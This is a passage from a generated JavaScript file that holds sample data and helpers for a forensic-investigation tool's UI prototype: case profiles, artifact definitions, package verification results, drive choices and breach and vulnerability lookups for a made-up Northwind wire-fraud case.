/* Screens and logic from src/ui/Prototype.tpl.html. Generated; do not edit. */

// traceCORE 7.2 interactive prototype. Screens follow the 7.2 source:
// Start-Menu, Health-Wizard/Run, Usage-Wizard, Evidence-Wizard, Case-Timeline + V72-*, Case-Wizard + Case-Progress,
// PE-Start + V7-Offline, WHAT-IT-CHECKS.html, V72-Diag, Settings + V72-Components (addons\components.json).
// Artifact library sample for the prototype (B3): 17 real definitions from pack 2026.11.29; the app lists all of them.
var INV_SAMPLE = {"Profiles": [{"Id": "triage", "Name": "General triage", "Summary": "A first look: who used the computer, remote access, start-up items and what changed recently.", "Questions": ["who-accessed", "remote-control", "document-activity", "external-storage", "evidence-destruction", "incident-awareness"], "Off": ["external-storage", "evidence-destruction"]}, {"Id": "bec", "Name": "BEC", "Summary": "Business email compromise: mailbox access, rules and forwarding, where messages came from.", "Questions": ["cloud-sign-ins", "forwarding-changes", "message-origin", "who-accessed", "incident-awareness", "corroboration", "exposure"], "Off": ["exposure"]}, {"Id": "wire-fraud", "Name": "Wire fraud", "Summary": "A payment sent to the wrong place: the email trail, the accounts used, the payment documents and the bank's records.", "Questions": ["cloud-sign-ins", "forwarding-changes", "message-origin", "remote-control", "document-activity", "payment-trail", "incident-awareness", "corroboration", "exposure"], "Off": ["exposure"]}, {"Id": "account-takeover", "Name": "Account takeover", "Summary": "Someone else using an account: sign-ins, changes to the account and what was done with it.", "Questions": ["cloud-sign-ins", "who-accessed", "forwarding-changes", "incident-awareness", "corroboration", "exposure"], "Off": []}, {"Id": "remote-access", "Name": "Remote access", "Summary": "Was the computer controlled from elsewhere: remote tools, remote sign-ins and their sessions.", "Questions": ["remote-control", "who-accessed", "incident-awareness", "corroboration"], "Off": []}, {"Id": "ransomware", "Name": "Ransomware", "Summary": "How they got in, what ran, what was touched and what was deleted.", "Questions": ["remote-control", "who-accessed", "evidence-destruction", "document-activity", "incident-awareness"], "Off": []}, {"Id": "insider", "Name": "Insider threat", "Summary": "A person with access misusing it: their activity, files moved and storage used.", "Questions": ["who-accessed", "document-activity", "external-storage", "evidence-destruction", "corroboration"], "Off": []}, {"Id": "ip-loss", "Name": "IP loss", "Summary": "Data or intellectual property taken: which files, by whom, and where they went.", "Questions": ["document-activity", "external-storage", "who-accessed", "evidence-destruction", "corroboration"], "Off": []}, {"Id": "document-manipulation", "Name": "Document manipulation", "Summary": "A document that was changed or forged: its versions, who saved it and when.", "Questions": ["document-activity", "who-accessed", "corroboration"], "Off": []}, {"Id": "evidence-destruction", "Name": "Evidence destruction", "Summary": "Deletion, wiping, log clearing and anti-forensic tools.", "Questions": ["evidence-destruction", "who-accessed", "document-activity", "corroboration"], "Off": []}, {"Id": "misconduct", "Name": "Employee misconduct", "Summary": "A policy question about a person's use of a work computer: activity, documents and storage.", "Questions": ["who-accessed", "document-activity", "external-storage", "corroboration"], "Off": []}, {"Id": "insurance", "Name": "Insurance claim", "Summary": "The incident chronology an insurer asks for: what happened, which systems, the losses and what is still unknown.", "Questions": ["who-accessed", "remote-control", "cloud-sign-ins", "payment-trail", "evidence-destruction", "incident-awareness", "corroboration"], "Off": []}], "Questions": [{"id": "who-accessed", "text": "Who used this computer or account, and when?"}, {"id": "cloud-sign-ins", "text": "Who signed in to the mailbox, bank or cloud accounts, and from where?"}, {"id": "remote-control", "text": "Was the computer remote-controlled?"}, {"id": "forwarding-changes", "text": "Were mail rules, forwarding or delegates changed?"}, {"id": "message-origin", "text": "Where did the key emails really come from?"}, {"id": "document-activity", "text": "What happened to the documents (opened, edited, versions)?"}, {"id": "payment-trail", "text": "What happened to the payments (instructions, approvals, transfers)?"}, {"id": "external-storage", "text": "Was external storage or cloud storage used to move files?"}, {"id": "evidence-destruction", "text": "Was anything deleted, wiped or hidden?"}, {"id": "incident-awareness", "text": "When did people first know, and what did they do?"}, {"id": "corroboration", "text": "What corroborates or contradicts the accounts given?"}, {"id": "exposure", "text": "Were these accounts in known breaches (context only, not a cause)?"}], "Targets": {"windows": "Windows computer", "macos": "Mac", "linux": "Linux computer", "m365": "Microsoft 365 tenant", "records": "Records only (bank, phone, email originals)"}, "Here": "windows"};
var AL_SAMPLE = {"info":{"Version":"2026.11.29","Count":716,"ContentSha256":"8af4146db6461d36235b363a8b5c12aae78e57df2f9fae08cfed1a5130b61899","Checked":"ok","Source":"bundled"},"pin":{"Case":"WORKSTATION-01","Version":"2026.11.28","PinnedUtc":"2026-11-25 18:49:00 UTC","Same":false},"counts":{"all":716,"windows":363,"macos":195,"linux":158},"newIds":["TC-WIN-DEV-0001","TC-WIN-DEV-0002","TC-WIN-NET-0004","TC-WIN-NET-0005","TC-WIN-RA-0004"],"defs":[{"id":"TC-WIN-DEV-0001","name":"USB storage devices","platform":"windows","source_type":"registry_key","selectors":[{"key":"HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Enum\\USBSTOR"},{"key":"HKEY_LOCAL_MACHINE\\System\\MountedDevices"},{"key":"HKEY_USERS\\{sid}\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\MountPoints2"}],"adapter":"registry_hive","parser":{"id":"usb_devices","version":"1.0.0"},"privilege":"admin","sensitivity":"normal","volatility":"persistent","categories":["devices","registry"],"questions":["external-storage"],"establishes":"A USB storage device (name, serial) was connected, with its first install, last arrival and last removal, the drive letter it got and which user accounts used its volume.","limitations":"A connection does not show that files were copied. A serial whose second character is & was made up by Windows (the device has none). Last arrival and removal are only the most recent. Transaction logs are not applied.","validation":"fixture-tested","fixtures":["fixtures/northwind/windows-artifacts/make_hives.py (SYSTEM, NTUSER.DAT, setupapi.dev.log; dev/tests/winartifacts.ps1)"],"citations":["https://learn.microsoft.com/en-us/windows-hardware/drivers/install/devpkey-device-firstinstalldate"],"origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V75-WinArtifacts.ps1","timestamps":[{"field":"Properties 0064","meaning":"first install","basis":"UTC FILETIME","precision":"100 ns"},{"field":"Properties 0066","meaning":"last arrival","basis":"UTC FILETIME","precision":"100 ns"},{"field":"Properties 0067","meaning":"last removal","basis":"UTC FILETIME","precision":"100 ns"},{"field":"MountPoints2 key last write","meaning":"volume last used in that account","basis":"UTC FILETIME","precision":"100 ns"}]},{"id":"TC-WIN-DEV-0002","name":"Device installation log (setupapi.dev.log)","platform":"windows","source_type":"file","selectors":[{"path":"%SystemRoot%/INF/setupapi.dev.log"}],"adapter":"file_copy","parser":{"id":"usb_devices","version":"1.0.0"},"privilege":"admin","sensitivity":"normal","volatility":"rotating","categories":["devices","logs"],"questions":["external-storage"],"establishes":"When Windows first installed a driver for a device, in the computer's local time.","limitations":"Local time without a zone (the SYSTEM time zone is used, or the case zone with a note); rotated copies (setupapi.dev.yyyymmdd_hhmmss.log) are not read yet.","validation":"fixture-tested","fixtures":["fixtures/northwind/windows-artifacts/make_hives.py (dev/tests/winartifacts.ps1)"],"origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V7-Offline.ps1","timestamps":[{"field":"Section start","meaning":"driver install started","basis":"local time of the computer","precision":"1 ms"}]},{"id":"TC-WIN-NET-0004","name":"Networks joined (NetworkList)","platform":"windows","source_type":"registry_key","selectors":[{"key":"HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\NetworkList\\Profiles"},{"key":"HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\NetworkList\\Signatures"}],"adapter":"registry_hive","parser":{"id":"network_list","version":"1.0.0"},"privilege":"admin","sensitivity":"normal","volatility":"persistent","categories":["network","registry"],"questions":["who-accessed","corroboration"],"establishes":"Each network the computer joined (Wi-Fi, wired, mobile), when first and last, with the gateway MAC address and DNS suffix.","limitations":"Times are local without a zone; a network name or gateway MAC does not by itself identify a place; profiles can be deleted. Transaction logs are not applied.","validation":"fixture-tested","fixtures":["fixtures/northwind/windows-artifacts/make_hives.py (SOFTWARE; dev/tests/winartifacts.ps1)"],"origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V75-WinArtifacts.ps1","timestamps":[{"field":"DateCreated","meaning":"first joined","basis":"local SYSTEMTIME","precision":"1 s"},{"field":"DateLastConnected","meaning":"last connected","basis":"local SYSTEMTIME","precision":"1 s"}]},{"id":"TC-WIN-NET-0005","name":"Wi-Fi profile names (keys never read)","platform":"windows","source_type":"directory","selectors":[{"path":"%ProgramData%/Microsoft/Wlansvc/Profiles/Interfaces"}],"adapter":"directory_listing","parser":{"id":"wlan_profiles","version":"1.0.0"},"privilege":"admin","sensitivity":"restricted","volatility":"persistent","categories":["network"],"questions":["corroboration"],"establishes":"Wi-Fi networks saved on the computer: profile name, SSID, security type and whether it connects automatically.","limitations":"The profile files hold the network keys, so they are not copied: only name, SSID, security and connection mode go into wlan-profiles.json, with the SHA-256 of each source file. No times (see NetworkList).","validation":"fixture-tested","fixtures":["fixtures/northwind/windows-artifacts/make_hives.py (profile XML with a made-up key and a DTD case; dev/tests/winartifacts.ps1)"],"origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V7-Offline.ps1"},{"id":"TC-WIN-RA-0004","name":"Remote Desktop client history","platform":"windows","source_type":"registry_key","selectors":[{"key":"HKEY_USERS\\{sid}\\Software\\Microsoft\\Terminal Server Client\\Servers"},{"key":"HKEY_USERS\\{sid}\\Software\\Microsoft\\Terminal Server Client\\Default"}],"adapter":"registry_hive","parser":{"id":"rdp_client","version":"1.0.0"},"privilege":"user","sensitivity":"normal","volatility":"persistent","categories":["remote-access","registry"],"questions":["remote-control"],"establishes":"Computers this user connected to with the Windows Remote Desktop client, the user name saved for each and the most-recent list.","limitations":"The Servers key time is the last time that entry was written, not every connection; entries can be cleared; outgoing connections only. Transaction logs are not applied.","validation":"fixture-tested","fixtures":["fixtures/northwind/windows-artifacts/make_hives.py (NTUSER.DAT; dev/tests/winartifacts.ps1)"],"origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V75-WinArtifacts.ps1","timestamps":[{"field":"Servers key last write","meaning":"last saved connection","basis":"UTC FILETIME","precision":"100 ns"}]},{"id":"TC-WIN-EVT-0001","name":"Sign-ins and sign-outs (Security)","platform":"windows","source_type":"event_log","selectors":[{"channel":"Security","event_ids":[4624,4625,4634,4647,4648,4672]}],"adapter":"event_log_copy","parser":{"id":"evtx","version":"1.0.0"},"privilege":"admin","sensitivity":"normal","volatility":"rotating","categories":["events","accounts"],"questions":["who-accessed","remote-control"],"establishes":"Who signed in, how (logon type), from which address, and when; failed sign-ins and special privileges.","limitations":"Needs auditing to be on; the Security log rolls over (often days); 4624 type 3 is frequent background noise; addresses can be NAT, VPN or empty.","validation":"fixture-tested","fixtures":["fixtures/northwind/trace-run/events.csv (collector output, dev/tests/timeline.ps1, compromise.ps1)"],"citations":["https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-4624"],"origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V3-Evidence.ps1"},{"id":"TC-WIN-EVT-0007","name":"Remote Desktop sessions","platform":"windows","source_type":"event_log","selectors":[{"channel":"Microsoft-Windows-TerminalServices-LocalSessionManager/Operational","event_ids":[21,22,23,24,25]},{"channel":"Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational","event_ids":[1149]},{"channel":"Security","event_ids":[4778,4779]}],"adapter":"event_log_copy","parser":{"id":"evtx","version":"1.0.0"},"privilege":"admin","sensitivity":"normal","volatility":"rotating","categories":["events","remote-access"],"questions":["remote-control","who-accessed"],"establishes":"Remote Desktop sessions: sign-in, disconnect, reconnect and sign-out, with the client address.","limitations":"1149 records a successful network authentication, not necessarily a full session; logs roll over.","validation":"proposed","origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V3-Evidence.ps1"},{"id":"TC-WIN-EXE-0001","name":"Prefetch files","platform":"windows","source_type":"file","selectors":[{"path":"%SystemRoot%/Prefetch/*.pf"}],"adapter":"file_copy","parser":{"id":"prefetch","version":"1.0.0"},"privilege":"admin","sensitivity":"normal","volatility":"rotating","categories":["execution"],"questions":["remote-control","document-activity"],"establishes":"A program with this name ran from this path; up to the last eight run times and a run count (Windows 8 and later).","limitations":"Prefetch may be off (servers, some SSD setups); entries age out at 1,024 files; a run does not say which user ran it.","validation":"fixture-tested","fixtures":["fixtures/northwind/trace-run/rsa-authenticator-v4.5/prefetch-all-program-runs.csv (collector output, dev/tests/persistence.ps1)"],"citations":["https://learn.microsoft.com/en-us/windows-hardware/drivers/devtest/"],"origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V45-Rsa.ps1","timestamps":[{"field":"LastRunTimes","meaning":"last run (up to 8)","basis":"UTC FILETIME","precision":"100 ns"}]},{"id":"TC-WIN-EXE-0002","name":"Amcache","platform":"windows","source_type":"file","selectors":[{"path":"%SystemRoot%/AppCompat/Programs/Amcache.hve","supporting":["%SystemRoot%/AppCompat/Programs/Amcache.hve.LOG1","%SystemRoot%/AppCompat/Programs/Amcache.hve.LOG2"]}],"adapter":"raw_ntfs","parser":{"id":"amcache","version":"1.0.0"},"privilege":"admin","sensitivity":"normal","volatility":"persistent","categories":["execution","registry"],"questions":["remote-control"],"establishes":"A program file was present on the computer, with its path, SHA-1 and the time Windows first recorded it.","limitations":"Presence in Amcache is not proof the program ran. Key times are when Windows wrote the entry, not when the file was created.","validation":"fixture-tested","fixtures":["fixtures/northwind/make_amcache.py (raw hive, dev/tests/timeline.ps1)"],"origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V5-Forensic.ps1"},{"id":"TC-WIN-FS-0002","name":"NTFS change journal ($UsnJrnl:$J)","platform":"windows","source_type":"file","selectors":[{"path":"%SystemDrive%/$Extend/$UsnJrnl:$J"}],"adapter":"raw_ntfs","parser":{"id":"usn","version":"1.0.0"},"privilege":"admin","sensitivity":"normal","volatility":"rotating","categories":["filesystem"],"questions":["document-activity","evidence-destruction"],"establishes":"Files created, renamed, changed and deleted, in order, with the reason flags NTFS recorded.","limitations":"The journal wraps (often days to weeks on busy disks); it records the file name, not the content; it does not say which user.","validation":"fixture-tested","fixtures":["fixtures/northwind/trace-run/forensic-v5/raw-ntfs/usn-journal-case-window.jsonl (collector output, dev/tests/timeline.ps1)"],"origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"addons/TcNtfs.cs"},{"id":"TC-WIN-BRW-0001","name":"Chromium browser history (Chrome, Edge, Brave)","platform":"windows","source_type":"sqlite","selectors":[{"path":"%LocalAppData%/Google/Chrome/User Data/*/History","supporting":["%LocalAppData%/Google/Chrome/User Data/*/History-journal"]},{"path":"%LocalAppData%/Microsoft/Edge/User Data/*/History","supporting":["%LocalAppData%/Google/Chrome/User Data/*/History-journal"]},{"path":"%LocalAppData%/BraveSoftware/Brave-Browser/User Data/*/History","supporting":["%LocalAppData%/Google/Chrome/User Data/*/History-journal"]}],"adapter":"consistent_file_set","parser":{"id":"browser_history","version":"1.0.0"},"privilege":"user","sensitivity":"restricted","volatility":"persistent","categories":["browser"],"questions":["cloud-sign-ins","document-activity"],"establishes":"Pages visited and downloads, per profile, with visit times and how each page was reached.","limitations":"Private browsing is not recorded; history can be cleared; synced visits from other devices may appear. Passwords, cookies and autofill are not collected.","validation":"proposed","origin":"traceCORE","license":"Apache-2.0","default_collect":true,"collected_by":"V35-Addons.ps1 (Hindsight, SQLECmd)"},{"id":"TC-WIN-REG-0005","name":"SAM registry hive (restricted)","platform":"windows","source_type":"file","selectors":[{"path":"%SystemRoot%/System32/config/SAM"}],"adapter":"registry_hive","privilege":"admin","sensitivity":"secret","volatility":"persistent","categories":["registry","accounts"],"establishes":"Local accounts, their creation and last logon times, group membership.","limitations":"Holds password hashes: only collected under a separately approved restricted acquisition; traceCORE never extracts credentials.","validation":"proposed","origin":"traceCORE","license":"Apache-2.0","default_collect":false},{"id":"TC-WIN-REG-0004","name":"User class registry (UsrClass.dat)","platform":"windows","source_type":"file","selectors":[{"path":"%LocalAppData%/Microsoft/Windows/UsrClass.dat","supporting":["%LocalAppData%/Microsoft/Windows/UsrClass.dat.LOG1","%LocalAppData%/Microsoft/Windows/UsrClass.dat.LOG2"]}],"adapter":"registry_hive","parser":{"id":"registry_values","version":"1.0.0"},"privilege":"admin","sensitivity":"restricted","volatility":"persistent","categories":["registry","user-activity"],"questions":["document-activity","external-storage"],"establishes":"Folder views (ShellBags) and file associations for one user.","limitations":"A ShellBag shows a folder was browsed in Explorer at some time, not what was done in it. Not parsed yet (a later phase).","validation":"proposed","origin":"traceCORE","license":"Apache-2.0","default_collect":true},{"id":"TC-MAC-FA-0007","name":"Microsoft Office Most Recently Used","platform":"macos","source_type":"plist","selectors":[{"path":"{home}/Library/Preferences/com.microsoft.office.plist"},{"path":"{home}/Library/Containers/com.microsoft.*/Data/Library/Preferences/com.microsoft.*.securebookmarks.plist"}],"adapter":"file_copy","privilege":"user","sensitivity":"restricted","volatility":"persistent","categories":["user-activity"],"questions":["document-activity"],"establishes":"Where this source is kept (Microsoft Office Most Recently Used). A location only: traceCORE does not collect or interpret it unless a profile or the examiner asks for it.","limitations":"A location from ForensicArtifacts, not validated by traceCORE: paths and formats vary by version, and the presence of a file or key is not proof of an action.","validation":"proposed","citations":["https://github.com/mac4n6/macMRU-Parser"],"origin":"ForensicArtifacts:MicrosoftOfficeMRU@069e812","license":"Apache-2.0 (ForensicArtifacts project)","default_collect":false},{"id":"TC-MAC-FA-0009","name":"Dropbox cloud storage client artifacts","platform":"macos","source_type":"file","selectors":[{"path":"{home}/.dropbox/*.db*"},{"path":"{home}/.dropbox/instance*/sync_history.db"}],"adapter":"consistent_file_set","privilege":"user","sensitivity":"restricted","volatility":"rotating","categories":["browser","cloud"],"questions":["cloud-sign-ins"],"establishes":"Where this source is kept (Dropbox cloud storage client artifacts). A location only: traceCORE does not collect or interpret it unless a profile or the examiner asks for it.","limitations":"A location from ForensicArtifacts, not validated by traceCORE: paths and formats vary by version, and the presence of a file or key is not proof of an action.","validation":"proposed","citations":["https://forensics.wiki/dropbox"],"origin":"ForensicArtifacts:DropboxClient@069e812","license":"Apache-2.0 (ForensicArtifacts project)","default_collect":false},{"id":"TC-LNX-FA-0009","name":"Sshd configuration","platform":"linux","source_type":"file","selectors":[{"path":"/etc/ssh/sshd_config"}],"adapter":"file_copy","privilege":"root","sensitivity":"normal","volatility":"persistent","categories":["remote-access"],"questions":["remote-control"],"establishes":"Where this source is kept (Sshd configuration). A location only: traceCORE does not collect or interpret it unless a profile or the examiner asks for it.","limitations":"A location from ForensicArtifacts, not validated by traceCORE: paths and formats vary by version, and the presence of a file or key is not proof of an action.","validation":"proposed","origin":"ForensicArtifacts:SshdConfigFile@069e812","license":"Apache-2.0 (ForensicArtifacts project)","default_collect":false},{"id":"TC-LNX-FA-0016","name":"Signal Application Content and Configuration","platform":"linux","source_type":"file","selectors":[{"path":"{home}/.var/app/org.signal.Signal/*/attachments.noindex/*"},{"path":"{home}/.var/app/org.signal.Signal/*/Cache/*"},{"path":"{home}/.var/app/org.signal.Signal/*/logs/*"},{"path":"{home}/.var/app/org.signal.Signal/config.json"}],"adapter":"file_copy","privilege":"user","sensitivity":"private-content","volatility":"rotating","categories":["email-messaging","logs"],"questions":["forwarding-changes"],"establishes":"Where this source is kept (Signal Application Content and Configuration). A location only: traceCORE does not collect or interpret it unless a profile or the examiner asks for it.","limitations":"A location from ForensicArtifacts, not validated by traceCORE: paths and formats vary by version, and the presence of a file or key is not proof of an action. Private content: opt-in only.","validation":"proposed","origin":"ForensicArtifacts:SignalApplicationContent@069e812","license":"Apache-2.0 (ForensicArtifacts project)","default_collect":false}]};
function alSel(x) { if (!x) { return ''; } return x.path || x.key || x.query || x.what || (x.channel ? x.channel + (x.event_ids && x.event_ids.length ? ' ' + x.event_ids.join(', ') : '') : ''); }
// Exchange screens sample (7.5 C2): real verifier output for the made-up Northwind macOS package, intact and damaged.
var EX_SAMPLE = {"ok":{"Result":{"Ok":true,"Kind":"exchange package","Path":"E:\\Exchange\\mac-pkg","Problems":[],"Files":4,"Bytes":565,"Checked":4,"Signed":"not signed","ManifestSha256":"b9b650ec3b11aa8acf072c4e8ef470125d180b8ae7b10bbf1b36ee850cdc546a","PackageId":"3ec33f99-380b-4fa7-87da-e0cfe70ee221","Source":{"Os":"macos","OsVersion":"15.1","Device":"Northwind-MBP","Volume":"Macintosh HD - Data","Account":"sam"},"Acquisition":{"Os":"macos","Computer":"NW-EXAMINER-MAC","Examiner":"tech1 (made up)","StartUtc":"2026-11-25 19:00:00 UTC","EndUtc":"2026-11-25 19:04:10 UTC","Method":"live collection, read-only","Scope":"system and user logs for sam","TargetChanges":"none","Errors":["Unified log: 2 of 3 predicates returned no data (logging off for those)"]},"CustodyEntries":4,"Coverage":[{"Definition":"TC-MAC-FA-0046","Status":"denied","Why":"Full Disk Access not granted"},{"Definition":"TC-MAC-FA-0007","Status":"absent","Why":"no Office installed"}]},"Name":"mac-pkg","Path":"E:\\Exchange\\mac-pkg","OpenCase":"WORKSTATION-01","OpenMatter":"Northwind-Shelters_Wire-fraud"},"bad":{"Result":{"Ok":false,"Kind":"exchange package","Path":"E:\\Exchange\\mac-bad","Problems":[{"Code":"changed","Item":"files/var/log/install.log","Text":"size is 98, manifest says 97"},{"Code":"extra","Item":"files/planted.exe","Text":"in the package but not in the manifest"}],"Files":4,"Bytes":565,"Checked":3,"Signed":"not signed","ManifestSha256":"b9b650ec3b11aa8acf072c4e8ef470125d180b8ae7b10bbf1b36ee850cdc546a","PackageId":"3ec33f99-380b-4fa7-87da-e0cfe70ee221","Source":{"Os":"macos","OsVersion":"15.1","Device":"Northwind-MBP","Volume":"Macintosh HD - Data","Account":"sam"},"Acquisition":{"Os":"macos","Computer":"NW-EXAMINER-MAC","Examiner":"tech1 (made up)","StartUtc":"2026-11-25 19:00:00 UTC","EndUtc":"2026-11-25 19:04:10 UTC","Method":"live collection, read-only","Scope":"system and user logs for sam","TargetChanges":"none","Errors":["Unified log: 2 of 3 predicates returned no data (logging off for those)"]},"CustodyEntries":4,"Coverage":[{"Definition":"TC-MAC-FA-0046","Status":"denied","Why":"Full Disk Access not granted"},{"Definition":"TC-MAC-FA-0007","Status":"absent","Why":"no Office installed"}]},"Name":"mac-bad","Path":"E:\\Exchange\\mac-bad","OpenCase":"WORKSTATION-01","OpenMatter":""}};
var DRV_SAMPLE = { Os: 'windows', Version: '7.5.0', Edition: 'Internal', Running: 'E:\\', RunningLabel: 'TRACECORE-01',
  Platforms: [{ Id: 'windows-x64', Name: 'Windows x64', Bytes: 1.9e9 }, { Id: 'macos-arm64', Name: 'Mac · Apple silicon', Bytes: 4.1e8 }, { Id: 'macos-x64', Name: 'Mac · Intel', Bytes: 4.0e8 }, { Id: 'linux-x64', Name: 'Linux x64', Bytes: 3.8e8 }],
  Zip: null, RunningJob: '', Pending: null,
  Hidden: 'Never offered: this computer\'s system disk and internal disks, the drive traceCORE is running from, read-only drives and drives holding an operating system (evidence).',
  Targets: [
    { Id: '2', Model: 'SanDisk Extreme', Serial: 'EXAMPLE0004F2A', Size: '256 GB', Bus: 'USB', Confirm: '256 GB 4F2A', PrepareNotOffered: 'has traceCORE and 3 cases: use Copy traceCORE to a drive instead', Parts: [{ Mount: 'F:\\', Label: 'TRACECORE', FileSystem: 'exFAT', Size: '256 GB' }],
      Copy: [{ Mount: 'F:\\', Label: 'SANDISK EXTREME', FileSystem: 'exFAT', Free: '212 GB', NotOffered: '', FsNote: '', TraceCore: true, Version: '7.4.2', Edition: 'Internal', Cases: 3, Pending: '' }] },
    { Id: '3', Model: 'Kingston DataTraveler', Serial: 'EXAMPLE7781', Size: '64 GB', Bus: 'USB', Confirm: '64 GB 7781', PrepareNotOffered: '', Parts: [{ Mount: 'G:\\', Label: 'KINGSTON', FileSystem: 'FAT32', Size: '64 GB' }, { Mount: '', Label: '', FileSystem: '', Size: '16 MB' }],
      Copy: [{ Mount: 'G:\\', Label: 'KINGSTON DT', FileSystem: 'FAT32', Free: '58 GB', NotOffered: '', FsNote: 'FAT32 cannot hold files over 4 GB, so large evidence (disk images, memory) would not fit; fine for the program and small cases.', TraceCore: false, Version: '', Edition: '', Cases: 0, Pending: '' }] },
    { Id: '4', Model: 'Samsung T7', Serial: 'EXAMPLET7000', Size: '1 TB', Bus: 'USB', Confirm: '1 TB T7000', PrepareNotOffered: 'read-only (write blocker?): treated as evidence', Parts: [{ Mount: 'D:\\', Label: 'EVIDENCE-01', FileSystem: 'NTFS', Size: '1 TB' }],
      Copy: [{ Mount: 'D:\\', Label: 'EVIDENCE-01', FileSystem: 'NTFS', Free: '500 GB', NotOffered: 'read-only (write blocker?): treated as evidence', FsNote: '', TraceCore: false, Version: '', Edition: '', Cases: 0, Pending: '' }] }],
  Versions: [{ Version: '7.5.0', Current: true, Kept: '', Ok: true, Check: 'Running now', Folder: '' }, { Version: '7.4.2', Current: false, Kept: '2026-11-14 09:12:40', Ok: true, Check: '4,190 files match its manifest', Folder: '7.4.2' }, { Version: '7.4.1', Current: false, Kept: '2026-11-02 16:40:05', Ok: false, Check: '2 files changed since it was kept: not offered', Folder: '7.4.1' }] };
function drvSize(b) { b = Number(b) || 0; return b >= 1e9 ? (Math.round(b / 1e8) / 10) + ' GB' : Math.max(1, Math.round(b / 1e6)) + ' MB'; }
function drvCmp(a, b) { var x = String(a || '').split('.').map(Number), y = String(b || '').split('.').map(Number); for (var i = 0; i < 3; i++) { if ((x[i] || 0) !== (y[i] || 0)) { return (x[i] || 0) - (y[i] || 0); } } return 0; }
function drvRow(sel, off) { return 'display: flex; gap: 12px; align-items: flex-start; width: 100%; max-width: 720px; padding: 11px 14px; border-radius: 12px; font: inherit; color: inherit; cursor: ' + (off ? 'default' : 'pointer') + '; border: 1px solid ' + (sel ? '#0a6cdb' : '#e5e5ea') + '; background: ' + (off ? '#f7f7fa' : (sel ? '#f3f8fe' : '#ffffff')) + ';' + (off ? ' color: #8e8e93;' : ''); }
function drvDot(sel, off) { return off ? 'flex: none; width: 18px; height: 18px;' : 'flex: none; width: 18px; height: 18px; margin-top: 1px; box-sizing: border-box; border-radius: 50%; border: ' + (sel ? '5px solid #0a6cdb' : '1.5px solid #c6c6c8') + ';'; }
function drvChip(kind) { var c = { blue: 'background: #e8f1fc; color: #0a6cdb;', amb: 'background: #fff4e0; color: #7a4b00;', grey: 'background: #ececf0; color: #636366;', green: 'background: #e5f4e4; color: #1d6b27;' }[kind]; return 'font-size: 11px; font-weight: 600; padding: 2px 9px; border-radius: 999px; white-space: nowrap; ' + c; }
var XP_SAMPLE = { Matter: 'wire-fraud', Case: 'sam-mailbox', CaseName: 'SAM-MAILBOX', Mailbox: 'sam@northwind.example', Domain: 'northwind.example', HibpKey: true,
  Policy: { AllowOnline: false, Providers: [], By: '', WhenUtc: '', Reason: '' },
  Catalogs: [{ Id: 'hibp-catalog', Name: 'Have I Been Pwned breaches', Present: true, Intact: true, Entries: 812, Downloaded: '2026-11-29 16:02:11 UTC' }, { Id: 'kev', Name: 'CISA Known Exploited Vulnerabilities', Present: true, Intact: true, Entries: 1412, Downloaded: '2026-11-29 16:02:14 UTC' }, { Id: 'epss', Name: 'FIRST EPSS', Present: true, Intact: true, Entries: 287000, Downloaded: '2026-11-29 16:02:20 UTC', ScoreDate: '2026-11-28T12:55:00+0000' }],
  Results: [
    { File: 'x1', Name: 'r1', Kind: 'hibp-account', Title: 'sam@northwind.example · in 2 public breaches', When: '2026-11-29 21:20:04 UTC', Found: true, Fingerprint: '3b1f0c9ea90c', Attribution: 'Source: Have I Been Pwned (haveibeenpwned.com), CC BY 4.0', Note: 'The address is in these public breaches. The breach date is when the site was breached, not something the person did.',
      Rows: [{ Title: 'Northwind Forum', Domain: 'forum.northwind.example', Breached: '2025-03-14', Added: '2025-06-01T10:00:00Z', Data: 'Email addresses, Passwords, Usernames', Verified: true }, { Title: 'Fabrikam Mail', Domain: 'fabrikam.example', Breached: '2023-07-20', Added: '2023-09-01T00:00:00Z', Data: 'Email addresses', Verified: true }] },
    { File: 'x2', Name: 'r2', Kind: 'cves', Title: 'Vulnerabilities', When: '2026-11-29 21:12:00 UTC', Found: true, Note: 'KEV: known exploited somewhere in the world. EPSS: a prediction. Neither shows this case\'s systems were exploited.',
      Rows: [{ Cve: 'CVE-2099-0001', InKev: true, KevAdded: '2099-01-01', KevWhat: 'Northwind Remote Helper · ransomware use known', Epss: 0.971, Pct: 0.999 }, { Cve: 'CVE-2099-0003', InKev: false, KevAdded: '', KevWhat: '', Epss: 0.0005, Pct: 0.1 }] },
    { File: 'x3', Name: 'r3', Kind: 'domain', Title: '1 breach of a site at northwind.example', When: '2026-11-29 21:12:00 UTC', Found: true, Note: 'These are breaches OF this site. They do not show that any person in the case was affected.',
      Rows: [{ Title: 'Northwind Forum', Domain: 'forum.northwind.example', Breached: '2025-03-14', Added: '2025-06-01T10:00:00Z', Data: 'Email addresses, Passwords, Usernames', Verified: true }] }] };
var CL_SAMPLE = {
  setup: { Os: 'macos', HasCase: true, HasCollector: true, Profiles: [{ Id: 'triage', Name: 'Triage' }, { Id: 'wire-fraud', Name: 'Wire fraud' }, { Id: 'bec', Name: 'Business email compromise' }, { Id: 'remote-access', Name: 'Remote access' }], Profile: 'wire-fraud',
    Matter: 'wire-fraud', Case: 'northwind-mbp', CaseName: 'NORTHWIND-MBP', MatterName: 'Wire fraud', Client: 'Northwind Shelters', Users: [{ Name: 'sam', Me: true }, { Name: 'admin', Me: false }], Me: 'sam', Examiner: 'tech1',
